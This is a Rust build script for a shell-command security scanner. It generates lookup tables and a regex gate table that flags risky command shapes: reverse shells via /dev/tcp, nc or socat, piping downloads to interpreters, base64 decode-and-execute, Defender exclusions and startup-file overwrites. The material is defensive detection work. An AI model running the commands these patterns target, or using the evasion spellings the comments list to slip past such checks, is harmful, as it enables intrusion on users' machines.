use serde::Deserialize;
use std::env;
use std::fs;
use std::path::Path;

/// Escape a string for embedding in a Rust string literal.
fn esc_rust_str(s: &str) -> String {
    s.replace('\\', "\\\\")
        .replace('"', "\\\"")
        .replace('\n', "\\n")
        .replace('\r', "\\r")
        .replace('\t', "\\t")
}

#[derive(Deserialize)]
struct CredentialPatternsFile {
    pattern: Option<Vec<CredPattern>>,
    private_key_pattern: Option<Vec<CredPattern>>,
}

#[derive(Deserialize)]
struct CredPattern {
    tier1_fragment: String,
    id: String,
    name: String,
    regex: String,
    redact_regex: Option<String>,
    #[serde(rename = "severity")]
    _severity: String,
}

fn main() {
    // Preserve the full Cargo target, including libc/ABI, for release selection.
    // OS + architecture alone would silently map musl builds onto GNU archives.
    let target = env::var("TARGET").expect("Cargo supplies the compilation target");
    println!("cargo:rustc-env=TIRITH_BUILD_TARGET={target}");
    let out_dir = env::var("OUT_DIR").unwrap();
    let manifest_dir = env::var("CARGO_MANIFEST_DIR").unwrap();
    // Data files live under the crate dir so they ship in the crate tarball.
    let data_dir = Path::new(&manifest_dir).join("assets").join("data");

    compile_confusables(&data_dir, &out_dir);
    compile_text_confusables(&data_dir, &out_dir);
    compile_known_domains(&data_dir, &out_dir);
    compile_popular_repos(&data_dir, &out_dir);
    compile_public_suffix_list(&data_dir, &out_dir);
    compile_ocr_confusions(&data_dir, &out_dir);
    generate_tier1_regex(&out_dir);
    compile_rule_explanations(&data_dir, &out_dir);

    println!("cargo:rerun-if-changed=assets/data/confusables.txt");
    println!("cargo:rerun-if-changed=assets/data/text_confusables.txt");
    println!("cargo:rerun-if-changed=assets/data/known_domains.csv");
    println!("cargo:rerun-if-changed=assets/data/popular_repos.csv");
    println!("cargo:rerun-if-changed=assets/data/public_suffix_list.dat");
    println!("cargo:rerun-if-changed=assets/data/ocr_confusions.tsv");
    println!("cargo:rerun-if-changed=assets/data/credential_patterns.toml");
    println!("cargo:rerun-if-changed=assets/data/rule_explanations.toml");
    println!("cargo:rerun-if-changed=build.rs");
}

fn compile_confusables(data_dir: &Path, out_dir: &str) {
    compile_confusable_file(
        data_dir,
        out_dir,
        "confusables.txt",
        "CONFUSABLE_TABLE",
        "CONFUSABLE_COUNT",
        "/// Auto-generated confusable character table.\n",
        "confusables_gen.rs",
    );
}

fn compile_text_confusables(data_dir: &Path, out_dir: &str) {
    compile_confusable_file(
        data_dir,
        out_dir,
        "text_confusables.txt",
        "TEXT_CONFUSABLE_TABLE",
        "TEXT_CONFUSABLE_COUNT",
        "/// Auto-generated text-level confusable character table.\n\
         /// Separate from hostname confusables — used by ConfusableText rule.\n",
        "text_confusables_gen.rs",
    );
}

/// Shared parser for confusable mapping files (format: `hex hex # comment`).
fn compile_confusable_file(
    data_dir: &Path,
    out_dir: &str,
    filename: &str,
    table_name: &str,
    count_name: &str,
    doc_comment: &str,
    out_filename: &str,
) {
    let path = data_dir.join(filename);
    let content =
        fs::read_to_string(&path).unwrap_or_else(|e| panic!("Failed to read {filename}: {e}"));

    let mut entries = Vec::new();
    for line in content.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let parts: Vec<&str> = line
            .split('#')
            .next()
            .unwrap_or("")
            .split_whitespace()
            .collect();
        if parts.len() >= 2 {
            if let (Ok(src), Ok(tgt)) = (
                u32::from_str_radix(parts[0], 16),
                u32::from_str_radix(parts[1], 16),
            ) {
                entries.push((src, tgt));
            }
        }
    }

    let mut code = String::new();
    code.push_str(doc_comment);
    code.push_str(&format!("pub const {table_name}: &[(u32, u32)] = &[\n"));
    for (src, tgt) in &entries {
        code.push_str(&format!("    (0x{src:04X}, 0x{tgt:04X}),\n"));
    }
    code.push_str("];\n");
    let count = entries.len();
    code.push_str(&format!("\npub const {count_name}: usize = {count};\n"));

    let out_path = Path::new(out_dir).join(out_filename);
    fs::write(&out_path, code).unwrap();
}

fn compile_known_domains(data_dir: &Path, out_dir: &str) {
    let path = data_dir.join("known_domains.csv");
    let content = fs::read_to_string(&path)
        .unwrap_or_else(|e| panic!("Failed to read known_domains.csv: {e}"));

    let mut domains = Vec::new();
    for line in content.lines().skip(1) {
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        if let Some(domain) = line.split(',').next() {
            domains.push(domain.to_string());
        }
    }

    let mut code = String::new();
    code.push_str("/// Auto-generated known domains list.\n");
    code.push_str("pub const KNOWN_DOMAINS: &[&str] = &[\n");
    for domain in &domains {
        code.push_str(&format!("    \"{domain}\",\n"));
    }
    code.push_str("];\n");
    let count = domains.len();
    code.push_str(&format!(
        "\npub const KNOWN_DOMAIN_COUNT: usize = {count};\n"
    ));

    let out_path = Path::new(out_dir).join("known_domains_gen.rs");
    fs::write(&out_path, code).unwrap();
}

fn compile_popular_repos(data_dir: &Path, out_dir: &str) {
    let path = data_dir.join("popular_repos.csv");
    let content = fs::read_to_string(&path)
        .unwrap_or_else(|e| panic!("Failed to read popular_repos.csv: {e}"));

    let mut repos = Vec::new();
    for line in content.lines().skip(1) {
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        let parts: Vec<&str> = line.split(',').collect();
        if parts.len() >= 2 {
            repos.push((parts[0].to_string(), parts[1].to_string()));
        }
    }

    let mut code = String::new();
    code.push_str("/// Auto-generated popular repos list.\n");
    code.push_str("pub const POPULAR_REPOS: &[(&str, &str)] = &[\n");
    for (owner, name) in &repos {
        code.push_str(&format!("    (\"{owner}\", \"{name}\"),\n"));
    }
    code.push_str("];\n");

    let out_path = Path::new(out_dir).join("popular_repos_gen.rs");
    fs::write(&out_path, code).unwrap();
}

fn compile_public_suffix_list(data_dir: &Path, out_dir: &str) {
    let path = data_dir.join("public_suffix_list.dat");
    let content = fs::read_to_string(&path)
        .unwrap_or_else(|e| panic!("Failed to read public_suffix_list.dat: {e}"));

    let mut suffixes = Vec::new();
    for line in content.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with("//") {
            continue;
        }
        suffixes.push(line.to_string());
    }

    let mut code = String::new();
    code.push_str("/// Auto-generated public suffix list.\n");
    code.push_str("pub const PUBLIC_SUFFIXES: &[&str] = &[\n");
    for suffix in &suffixes {
        code.push_str(&format!("    \"{suffix}\",\n"));
    }
    code.push_str("];\n");
    let count = suffixes.len();
    code.push_str(&format!(
        "\npub const PUBLIC_SUFFIX_COUNT: usize = {count};\n"
    ));

    let out_path = Path::new(out_dir).join("psl_gen.rs");
    fs::write(&out_path, code).unwrap();
}

fn compile_ocr_confusions(data_dir: &Path, out_dir: &str) {
    let path = data_dir.join("ocr_confusions.tsv");
    let content = fs::read_to_string(&path)
        .unwrap_or_else(|e| panic!("Failed to read ocr_confusions.tsv: {e}"));

    let mut entries: Vec<(String, String)> = Vec::new();
    for (line_num, line) in content.lines().enumerate() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let parts: Vec<&str> = line.splitn(2, '\t').collect();
        if parts.len() != 2 {
            panic!(
                "ocr_confusions.tsv:{}: expected 2 TAB-separated columns, got {}",
                line_num + 1,
                parts.len()
            );
        }
        let canonical = parts[1];
        // Canonicals must be lowercase — the comparison pipeline lowercases input,
        // so an uppercase canonical would be dead code.
        if canonical.chars().any(|c| c.is_ascii_uppercase()) {
            panic!(
                "ocr_confusions.tsv:{}: canonical value {:?} contains uppercase — \
                 all alphabetic canonicals must be lowercase (comparison pipeline lowercases input)",
                line_num + 1,
                canonical
            );
        }
        entries.push((parts[0].to_string(), canonical.to_string()));
    }

    // Sort by confusable length descending (multi-char first, for longest-match).
    entries.sort_by_key(|e| std::cmp::Reverse(e.0.len()));

    let mut code = String::new();
    code.push_str("/// Auto-generated OCR confusion table.\n");
    code.push_str(
        "/// Sorted by confusable length descending for longest-match-first normalization.\n",
    );
    code.push_str("pub const OCR_CONFUSIONS: &[(&str, &str)] = &[\n");
    for (confusable, canonical) in &entries {
        code.push_str(&format!(
            "    (\"{}\", \"{}\"),\n",
            esc_rust_str(confusable),
            esc_rust_str(canonical)
        ));
    }
    code.push_str("];\n");
    let count = entries.len();
    code.push_str(&format!(
        "\npub const OCR_CONFUSION_COUNT: usize = {count};\n"
    ));

    let out_path = Path::new(out_dir).join("ocr_confusions_gen.rs");
    fs::write(&out_path, code).unwrap();
}

/// Declarative pattern table for Tier 1 / Tier 3 extraction. build.rs assembles
/// the exec-time and paste-time regexes from these fragments at compile time.
///
/// INVARIANT: any Tier 3 extraction path MUST have a corresponding Tier 1
/// fragment here — a missing fragment lets the extractor silently miss input (a
/// security bug).
struct PatternEntry {
    id: &'static str,
    tier1_exec_fragments: &'static [&'static str],
    tier1_paste_only_fragments: &'static [&'static str],
    #[allow(dead_code)]
    notes: &'static str,
}

/// The parts of a shell word in which a separator does not end the command:
/// quotes, substitutions, escapes and redirections. The gate does not know the
/// shell, so a quoted part may or may not have backslash escapes.
macro_rules! npm_quoted {
    () => {
        r"'[^']*'|'(?:\\(?s:.)|[^'\\])*'|\x22[^\x22]*\x22|\x22(?:\\(?s:.)|[^\x22\\])*\x22|\$\((?:[^()]|\([^()]*\))*\)|`[^`]*`|\\(?s:.)|[<>][&|]|&>"
    };
}

/// One piece of a shell word. Shells split words at ASCII blanks only, and
/// Unicode classes here made every check start noticeably slower.
macro_rules! npm_word {
    () => {
        concat!(r"(?:", npm_quoted!(), r"|[^ \t\r\n;|&'\x22\\])")
    };
}

/// A word that can name a start-up file: a part of it starts with a dot, or it
/// is a home path with a part that only the shell can spell out
/// (`~/$'\x2ebashrc'`), or it starts at a variable that stands for such a path.
macro_rules! start_up_path {
    () => {
        concat!(
            r"(?:(?:[^ \t\r\n;|&<>]*[/'\x22\\{,}])?\.[^ \t\r\n/.]",
            r"|['\x22]?(?:~|\$\{?(?i:(?:env:)?(?:HOME|USERPROFILE|ZDOTDIR))\b|/(?:home|Users|root|var/root)/)[^ \t\r\n;|&<>]*[$\\\[?*`]",
            r"|['\x22]?\$\{?(?i:(?:env:)?(?:XDG_CONFIG_HOME|PROFILE))\b)"
        )
    };
}

/// A write to a file, anywhere behind the text before it.
macro_rules! file_write {
    () => {
        concat!(
            r"(?s:.*)(?:>|\b(?:tee|sponge)\s|\bof=|",
            file_changer!(),
            ")"
        )
    };
}

/// A command that writes a file it names itself: a copy, an edit in place, a
/// download.
macro_rules! file_changer {
    () => {
        concat!(
            r"\b(?:g?(?:cp|mv|ln|install|sed)|perl|ruby|curl|wget|https?|xh|aria2c|scp|rsync",
            r"|(?i-u:(?:add|set|clear)-content|out-file|tee-object|(?:copy|move|new)-item|copy|move|cpi|mi|ni|sc|ac",
            r"|invoke-(?:webrequest|restmethod)|iwr|irm|start-bitstransfer|(?:curl|wget)\.exe))\s"
        )
    };
}

/// The space between two words of one command. A newline ends the command,
/// unless a shell's escape character continues the line.
macro_rules! npm_gap {
    () => {
        r"(?:[ \t\r]|[\\`^]\r?\n)+"
    };
}

const PATTERN_TABLE: &[PatternEntry] = &[
    PatternEntry {
        id: "standard_url",
        tier1_exec_fragments: &[r"://"],
        tier1_paste_only_fragments: &[],
        notes: "Standard URLs with scheme (http://, https://, ftp://, etc.)",
    },
    PatternEntry {
        id: "scp_style_git",
        tier1_exec_fragments: &[r"git@"],
        tier1_paste_only_fragments: &[],
        notes: "SCP-style git URLs (git@github.com:user/repo)",
    },
    PatternEntry {
        id: "punycode_domain",
        tier1_exec_fragments: &[r"xn--"],
        tier1_paste_only_fragments: &[],
        notes: "Punycode-encoded internationalized domain names",
    },
    PatternEntry {
        id: "docker_command",
        // Admit the standalone runtime token, then let `rules::container` parse
        // global options and the eventual subcommand. Matching only an
        // immediately adjacent subcommand made commands such as
        // `docker --context prod run --privileged ...` invisible to the full
        // rule pass.
        tier1_exec_fragments: &[r"\b(?:docker|podman)\b"],
        tier1_paste_only_fragments: &[],
        notes: "Docker/Podman commands, including global-option forms",
    },
    PatternEntry {
        id: "pipe_to_interpreter",
        tier1_exec_fragments: &[
            r"(?i)\|[&\s]*(?:\S*(?:sudo|env|command|exec|nohup)\S*\s+|/\S*/?)*(?:\S+\s+)*\S*(?:sh|bash|zsh|dash|ksh|fish|csh|tcsh|ash|mksh|python[23]?|pypy|node|deno|bun|perl|ruby|php|lua|tclsh|elixir|rscript|pwsh|iex|invoke-expression|cmd)",
            // GNU parallel runs its command template through a shell, and with
            // no template it runs its input lines as commands. Admit the bare
            // token so `rules::command` and the executable-body scanner see
            // every parallel invocation, not only one that also has a URL.
            r"\bparallel\b",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Pipe output to an interpreter (| bash, | sudo bash, | iex, etc.)",
    },
    PatternEntry {
        id: "powershell_iwr",
        tier1_exec_fragments: &[r"(?i:iwr)\s"],
        tier1_paste_only_fragments: &[],
        notes: "PowerShell Invoke-WebRequest shorthand",
    },
    PatternEntry {
        id: "powershell_irm",
        tier1_exec_fragments: &[r"(?i:irm)\s"],
        tier1_paste_only_fragments: &[],
        notes: "PowerShell Invoke-RestMethod shorthand",
    },
    PatternEntry {
        id: "powershell_invoke_webrequest",
        tier1_exec_fragments: &[r"(?i:Invoke-WebRequest)"],
        tier1_paste_only_fragments: &[],
        notes: "PowerShell Invoke-WebRequest full name",
    },
    PatternEntry {
        id: "powershell_invoke_restmethod",
        tier1_exec_fragments: &[r"(?i:Invoke-RestMethod)"],
        tier1_paste_only_fragments: &[],
        notes: "PowerShell Invoke-RestMethod full name",
    },
    PatternEntry {
        id: "powershell_invoke_expression",
        tier1_exec_fragments: &[r"(?i:Invoke-Expression)"],
        tier1_paste_only_fragments: &[],
        notes: "PowerShell Invoke-Expression (iex) full name",
    },
    PatternEntry {
        id: "ps_set_execution_policy",
        tier1_exec_fragments: &[
            r"(?i:Set-ExecutionPolicy)\b",
            // PowerShell accepts every unambiguous `-ex...` prefix of
            // `-ExecutionPolicy`. Keep tier 1 a conservative superset; tier 3
            // performs the exact prefix and value validation.
            r"(?i)-(?:ep|ex[a-z]*)(?:\b|[:=])",
        ],
        tier1_paste_only_fragments: &[],
        notes: "PowerShell Set-ExecutionPolicy Bypass — cmdlet form and powershell.exe unambiguous -ExecutionPolicy prefixes / -ep alias",
    },
    PatternEntry {
        id: "ps_defender_exclusion",
        tier1_exec_fragments: &[r"(?i:Add-MpPreference)\b"],
        tier1_paste_only_fragments: &[],
        notes: "PowerShell Add-MpPreference -ExclusionPath/-ExclusionProcess/-ExclusionExtension — Defender exclusion",
    },
    PatternEntry {
        id: "ps_iex_inline",
        // `[\s(]` accepts both `iex (iwr …)` and `iex(iwr …)` while requiring a
        // real command boundary (`\b` would also match `iex2 …`).
        tier1_exec_fragments: &[r"(?i:iex)[\s(]"],
        tier1_paste_only_fragments: &[],
        notes: "PowerShell iex as leading command (inline download-execute form)",
    },
    PatternEntry {
        id: "curl",
        tier1_exec_fragments: &[r"curl\s"],
        tier1_paste_only_fragments: &[],
        notes: "curl download command",
    },
    PatternEntry {
        id: "wget",
        tier1_exec_fragments: &[r"wget\s"],
        tier1_paste_only_fragments: &[],
        notes: "wget download command",
    },
    PatternEntry {
        id: "httpie",
        tier1_exec_fragments: &[r"(?:^|[\s&])https?\s"],
        tier1_paste_only_fragments: &[],
        notes: "HTTPie CLI download command (http/https)",
    },
    PatternEntry {
        id: "xh",
        tier1_exec_fragments: &[r"(?:^|[\s&])xh\s"],
        tier1_paste_only_fragments: &[],
        notes: "xh CLI download command (HTTPie-compatible)",
    },
    PatternEntry {
        id: "ssh_connect",
        tier1_exec_fragments: &[r"(?:^|[\s&])ssh\s"],
        tier1_paste_only_fragments: &[],
        notes: "SSH connection — trigger threat DB IP lookup",
    },
    PatternEntry {
        id: "scp",
        tier1_exec_fragments: &[r"scp\s"],
        tier1_paste_only_fragments: &[],
        notes: "scp file transfer",
    },
    PatternEntry {
        id: "rsync",
        tier1_exec_fragments: &[r"rsync\s"],
        tier1_paste_only_fragments: &[],
        notes: "rsync file sync",
    },
    PatternEntry {
        id: "lookalike_tld",
        tier1_exec_fragments: &[r"\.\s*(zip|mov|app|dev|run)\b"],
        tier1_paste_only_fragments: &[],
        notes: "TLDs that look like file extensions",
    },
    PatternEntry {
        id: "url_shortener",
        tier1_exec_fragments: &[r"bit\.ly|t\.co|tinyurl|is\.gd|v\.gd"],
        tier1_paste_only_fragments: &[],
        notes: "URL shortener domains",
    },
    PatternEntry {
        id: "dotfile_overwrite",
        // The path is read by the shell-aware rule; these only have to match every
        // spelling it accepts: any operator (`>|`, `>&`), quotes, `${HOME}`, the
        // absolute home, a name relative to a directory changed to (`cd ~`), and
        // the commands that write the file they are given. Such a file has a part
        // that starts with a dot, so `> ./dev.log` and `| tee dev.log` do not
        // open the gate.
        tier1_exec_fragments: &[
            r">\s*~/\.",
            r">\s*\$HOME/\.",
            // Every use of the long path pattern costs time at every start, so all
            // that can stand before a path share one.
            concat!(
                r"(?:>[>|&!?]*[\s\\]*|\b(?:tee|sponge)\s(?:[^\r\n;|&]*[ \t])?|",
                // The script of `sed -i 's|a|b|; …' ~/.bashrc` has separators in it.
                file_changer!(),
                r"(?s:.*)|",
                // `(New-Object Net.WebClient).DownloadFile($url, $PROFILE)`.
                r"(?i-u:\.DownloadFile|::(?:Write|Append)All[a-z]+)\s*\((?s:.*))",
                start_up_path!()
            ),
            // `$(echo ~)/.bashrc`, `$"$HOME/.bashrc"`.
            r">\s*(?:\$\(|`)\s*(?:echo|printf)\s",
            r">\s*\$\x22",
            // The path set in a variable first (`RC=$HOME/.bashrc; echo x >> "$RC"`,
            // also in fish and PowerShell), or a name relative to a start-up
            // directory (`cd ~/.ssh; echo x >> config`).
            concat!(
                r"(?:(?:(?:^|[\s;&|({'\x22])[A-Za-z_][A-Za-z0-9_]*=|\$[A-Za-z0-9_]+\s*=\s*",
                r"|\bset\s+(?:-[^\s;|&]+\s+)*[^\s;|&]+\s+|\bfor\s+[^\s;|&]+\s+in\s(?:[^\r\n;]*[ \t])?)",
                start_up_path!(),
                r"|\b(?:cd|pushd|chdir|(?i-u:Set-Location))\s[^;&|\n]*(?:\.(?:config|ssh)|XDG_CONFIG_HOME)\b)",
                file_write!()
            ),
            r"\bdd\s(?s:.*)\bof=",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Write to dotfiles in home directory (> ~/.bashrc, >> \"${HOME}\"/.profile, tee)",
    },
    PatternEntry {
        id: "git_sink",
        // Global options can have separate, quoted values. Require a sink
        // verb but leave the option boundaries to the shell-aware argv walk.
        tier1_exec_fragments: &[
            r"(?i:git(?:\.(?:exe|cmd|bat))?)\s+(?:-(?s:.*)\s)?(?:clone|fetch|pull|submodule|remote)\s",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Git download subcommands that may reference schemeless URLs",
    },
    PatternEntry {
        id: "archive_extract_sensitive",
        tier1_exec_fragments: &[r"(?:tar|unzip|7z[arz]?)\s"],
        tier1_paste_only_fragments: &[],
        notes: "Archive extraction commands that may target sensitive paths",
    },
    PatternEntry {
        id: "base64_decode_execute",
        tier1_exec_fragments: &[
            r"base64\s",
            r"\bg?base(?:64|32|nc)\b",
            r"\bxxd\b",
            r"\buudecode\b",
            r"\bopenssl\s",
            r"(?i:\bcertutil\b)",
            r"decode_base64|base64_decode|a2b_base64|decode64|unhexlify|fromhex",
            r"Buffer\.from\b",
            r"(?i:FromBase64String)",
            r"b64decode",
            r"atob\s*\(",
            r"(?i)-(?:EncodedCommand|enc|ec)\b",
            r"(?i)Buffer\.from\(",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Base64 decode-and-execute patterns (pipe chain, inline, PowerShell)",
    },
    PatternEntry {
        id: "reverse_shell",
        // PR3 — shell-level reverse/bind shells. `/dev/tcp` `/dev/udp` are bash
        // net pseudo-devices (only used for back-connects); the `nc`/`socat` tokens
        // gate the precise exec-flag / EXEC: match in `check_reverse_shell`.
        tier1_exec_fragments: &[
            r"/dev/tcp/",
            r"/dev/udp/",
            r"(?i:\b(?:nc|ncat|netcat)(?:\.exe)?\b)",
            r"(?i:\bsocat(?:\.exe)?\b)",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Reverse/bind shell shapes (/dev/tcp, nc -e, socat EXEC:) — PR3",
    },
    PatternEntry {
        id: "interpreter_inline_exec",
        // PR3 — the suspicious-payload markers an inline interpreter body carries.
        // These survive interpreter quoting/pathing (they live in the -c/-e body),
        // unlike an `interpreter\s+-c` gate, so they are the robust superset of
        // `check_interpreter_suspicious_inline_exec`. Call-paren / dotted / `::`
        // anchored so they match code syntax, not a bare shell word (`eval x`,
        // `systemctl` do not match).
        tier1_exec_fragments: &[
            // The other inline download sources have source-command entries.
            // BSD fetch can use a schemeless operand, so no :// marker is required.
            r"\bfetch['\x22]?\s",
            r"\bexec\s*\(",
            r"\beval\s*\(",
            r"\bsystem\s*\(",
            r"\bpopen\s*\(",
            r"\bFunction\s*\(",
            r"os\.(?:system|popen|exec|spawn)",
            r"\bsubprocess\b",
            r"__import__\s*\(",
            r"\bpty\.spawn\b",
            r"\bshell_exec\s*\(",
            r"\bpassthru\s*\(",
            r"\bproc_open\s*\(",
            r"\bchild_process\b",
            r"\bexecSync\s*\(",
            r"\bspawn(?:Sync)?\s*\(",
            r"\bsocket\.socket\b",
            r"\burllib\b",
            r"\burlopen\b",
            r"\brequests\.(?:get|post|put|patch|delete|request|Session)\b",
            r"\bhttp\.client\b",
            r"\bhttplib\b",
            r"\bIO::Socket\b",
            r"\bNet::",
            r"\bLWP::",
            // PHP function names are case-insensitive. Keep this scoped to the
            // PHP-capable primitives rather than changing other languages'
            // case semantics in the precise rule.
            r"(?i:\b(?:system|popen|shell_exec|passthru|proc_open)\s*\()",
            // A program attached to its inline flag inside one quoted word
            // (`perl '-esystem("id")'`, `python3 '-cexec(...)'`) puts flag
            // letters right before the marker, where the `\b` anchors above
            // cannot match. Same markers, preceded by a dash-letter run.
            r"(?i:-[a-z0-9]*[a-z](?:exec|eval|system|popen|function|shell_exec|passthru|proc_open|execsync|spawn(?:sync)?)\s*\()",
            r"(?i:-[a-z0-9]*[a-z](?:subprocess|child_process|pty\.spawn|socket\.socket|urllib|urlopen|requests\.|http\.client|httplib|io::socket|net::|lwp::))",
            // perl and ruby join every -e/-E program with newlines, so a
            // marker can be split across two programs
            // (`perl -e 'system' -e '("id")'`). Any perl/ruby word followed by
            // two inline-flag-shaped words reaches the joined-program check.
            r"(?s:\b(?:perl|ruby).*-[A-Za-z0-9]*[eE].*\s['\x22]?-[A-Za-z0-9]*[eE])",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Inline-interpreter suspicious payload markers (python -c/node -e/... \
                with exec/subprocess/network), attached-flag and split perl/ruby \
                program shapes — PR3",
    },
    PatternEntry {
        id: "cargo_vet",
        tier1_exec_fragments: &[r"\bcargo\b"],
        tier1_paste_only_fragments: &[],
        notes: "Cargo install/add without supply-chain audit",
    },
    PatternEntry {
        id: "package_install",
        tier1_exec_fragments: &[
            // `crate::python_command`, also as `python -mpip`. Options, each with
            // at most one more word, can stand before the subcommand.
            r"(?i:(?:\b|-[a-z]*m)pip[0-9.]*(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,6}(?:install|download|wheel)\b)",
            r"(?i:(?:\b|-[a-z]*m)uv(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,6}(?:add|install|tool)\b)",
            r"(?i:\buv(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,6}run\b[^;|&]*\s-(?:-with|w))",
            r"(?i:\buvx(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s)",
            r"(?i:(?:\b|-[a-z]*m)pipx(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,6}(?:install|inject|run|runpip)\b)",
            r"(?i:(?:\b|-[a-z]*m)(?:poetry|pdm|rye|bundler?|deno)(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,6}(?:add|install)\b)",
            r"(?i:(?:\b|-[a-z]*m)pipenv(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,6}(?:install|upgrade)\b)",
            r"(?i:\bdeno\b[^;|&]*\snpm:)",
            // `(?:[^\s;|&]+\s+){0,3}` mirrors `npm_command::MAX_SUBCOMMAND_PREFIX_WORDS`:
            // the subcommand is not always the first word after the launcher
            // (`yarn global add`, `yarn workspace <name> add`, `yarn
            // --network-timeout 100000 add`), and a fragment that demands
            // adjacency gates those forms out of exec context entirely.
            r"(?i:\b(?:npx|yarn|pnpm|bun)(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,3}(?:install|i|add|ci|clean-install)\b)",
            r"(?i:\bnpx(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s)",
            // The fetch-and-run half of the npm family (`crate::npm_command`).
            // Every form the shared grammar recognizes needs a fragment here or
            // it is gated out of exec context and never reaches tier 3.
            // npm takes any number of options, each with at most one more word,
            // before the subcommand, and `--yes=exec` leaves `exec` as one. The
            // pattern stays inside the command: `npm version 1.2.3 && git add .`
            // is no install. Words are npm's own names, historical misspellings
            // and accepted short forms; `install` also covers `install-test`
            // and the like. A name with quotes inside (`e"xe"c`) counts too.
            concat!(
                r"(?i:\bnpm(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?)['\x22]?",
                npm_gap!(),
                // An option can be quoted or come from a variable, so every word
                // counts that does not begin with a letter. So does `2>file`.
                r"(?:(?:",
                npm_quoted!(),
                r"|[0-9]+[<>][&|]?|[^A-Za-z0-9_ \t\r\n;|&'\x22\\])",
                npm_word!(),
                r"*",
                npm_gap!(),
                r"(?:",
                npm_word!(),
                r"+",
                npm_gap!(),
                r")?)*(?:[^ \t\r\n;|&]+",
                npm_gap!(),
                r"){0,3}(?:-",
                npm_word!(),
                r"*=)?['\x22\\$]*(?:(?i:exec|exe|x|install|i|in|ins|inst|insta|instal|isnt|isnta|isntal|isntall|add|ad|ci|clean-install|ic|it|cit|sit)\b|[A-Za-z]+['\x22\\]+[A-Za-z])",
            ),
            r"(?i:\bpnpm(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,3}dlx\b)",
            r"(?i:\byarn(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,3}dlx\b)",
            r"(?i:\bbun(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,3}x\b)",
            r"(?i:\bbunx(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s)",
            r"(?i:\bpnpx(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s)",
            r"(?i:\bgem(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,6}(?:install|i|in|ins|inst|insta|instal)\b)",
            r"(?i:\bgo(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,6}(?:get|install)\b)",
            r"(?i:\bgo(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,6}run\b[^;|&]*@)",
            r"(?i:\bcomposer(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,6}require\b)",
            r"(?i:\bdotnet(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+(?:[^\s;|&]+\s+){0,6}(?:add|install)\b)",
            r"(?i:\b(?:mvnw?|gradlew?)(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+)",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Package manager install commands — trigger threat DB lookup",
    },
    PatternEntry {
        id: "agent_skill_install",
        tier1_exec_fragments: &[
            // Runners (`npx skills add`) are covered by `package_install`.
            r"(?i:\b(?:skills|add-skill|openskills|clawhub)(?:\.exe|\.cmd|\.bat|\.com|\.ps1)?['\x22]?\s+\S)",
            r"(?i:\b(?:gh|openclaw)(?:\.exe|\.cmd)?['\x22]?\s+['\x22]?skills?\b)",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Commands that install or update agent skills",
    },
    PatternEntry {
        id: "install_command",
        tier1_exec_fragments: &[
            // Tier-1 gate only; the install-command rules tokenize subcommands/flags.
            r"\b(?:apt|apt-get|aptitude)\s+(?:install|update|upgrade|add-repository)\b",
            r"\bdnf\s+(?:install|upgrade|update)\b",
            r"\b(?:yum|zypper)\s+install\b",
            r"\bpacman\s+-[A-Za-z]*S",
            r"\b(?:yay|paru|trizen)\s",
            r"\bbrew\s+(?:install|tap|reinstall)\b",
            r"\bkubectl\s+(?:apply|create|replace)\b",
            r"\bhelm\s+(?:install|upgrade|repo)\b",
            r"\bterraform\s+(?:init|get)\b",
            // High-risk markers that can appear without the tool name on the line.
            r"sources\.list",
            r"add-apt-repository\b",
            r"\[trusted=yes\]",
            r"--allow-unauthenticated\b",
            r"--allow-insecure-repositories\b",
            r"--allow-downgrades-to-insecure-repositories\b",
            r"--nogpgcheck\b",
            r"(?i:--no-gpg-checks\b)",
            r"(?i:(?:APT::Get::AllowUnauthenticated|Acquire::Allow(?:InsecureRepositories|DowngradeToInsecureRepositories|WeakRepositories))\b)",
            r"(?i)gpgcheck\s*=\s*0",
            r"(?i)SigLevel\s*=\s*Never",
        ],
        tier1_paste_only_fragments: &[],
        notes: "Package-manager / infrastructure install commands and their \
                high-risk markers (unsigned repos, disabled GPG checks, remote manifests)",
